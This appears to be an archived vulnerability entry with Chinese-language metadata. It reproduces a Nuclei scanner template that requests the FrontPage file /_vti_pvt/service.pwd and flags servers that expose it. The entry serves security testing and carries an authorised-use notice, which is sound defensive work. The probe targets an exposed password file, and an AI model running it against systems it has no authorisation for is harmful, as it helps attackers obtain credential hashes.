---
title: 'service-pwd: service.pwd - Sensitive Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: service pwd
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/service-pwd.yaml
biupoc_url: https://poc.biu.life/ti/qgwm6zoTCG14bIWNYYWI376vBNrzsmZmRxVZdOM_HE5meJ2DM1RTa7jUB0C-l9uhILQEXHIYvTI00rnz1MWSflcFev1X0CdDLhsXGL4
references:
- https://www.internetbankingaudits.com/list_of_vulnerabilities.htm
- https://pdfcoffee.com/packetstorm-google-dorks-list-pdf-free.html
- http://services.netscreen.com/restricted/sigupdates/nsm-updates/HTML/index.html
- https://www.scribd.com/document/750003702/nykaa
- https://hemprasad.wordpress.com/category/computer-network-security/page/2/
---

# service-pwd: service.pwd - Sensitive Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qgwm6zoTCG14bIWNYYWI376vBNrzsmZmRxVZdOM_HE5meJ2DM1RTa7jUB0C-l9uhILQEXHIYvTI00rnz1MWSflcFev1X0CdDLhsXGL4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：service pwd
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

service.pwd was discovered, which is likely to contain sensitive information.

## PoC

```yaml
id: service-pwd

info:
  name: service.pwd - Sensitive Information Disclosure
  author: pussycat0x
  severity: high
  description: service.pwd was discovered, which is likely to contain sensitive information.
  reference:
    - https://www.exploit-db.com/ghdb/7256
  metadata:
    max-request: 1
  tags: exposure,listing,service,edb,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/_vti_pvt/service.pwd"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "# -FrontPage-"
        part: body

      - type: status
        status:
          - 200
# digest: 4a0a004730450220726f938ec71c345d3f3db43700d6a08db900faa7b680eaf4b8260553da5b8106022100f0c87dc2f21a73669d6e648aebe1d1f40c86e3ebe379ccfc8aff11e826859431:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_service-pwd-service-pwd-sensitive-information-disclosure.yaml`](../../pocs/2025/2025_service-pwd-service-pwd-sensitive-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/service-pwd.yaml
- https://www.internetbankingaudits.com/list_of_vulnerabilities.htm
- https://pdfcoffee.com/packetstorm-google-dorks-list-pdf-free.html
- http://services.netscreen.com/restricted/sigupdates/nsm-updates/HTML/index.html
- https://www.scribd.com/document/750003702/nykaa
- https://hemprasad.wordpress.com/category/computer-network-security/page/2/
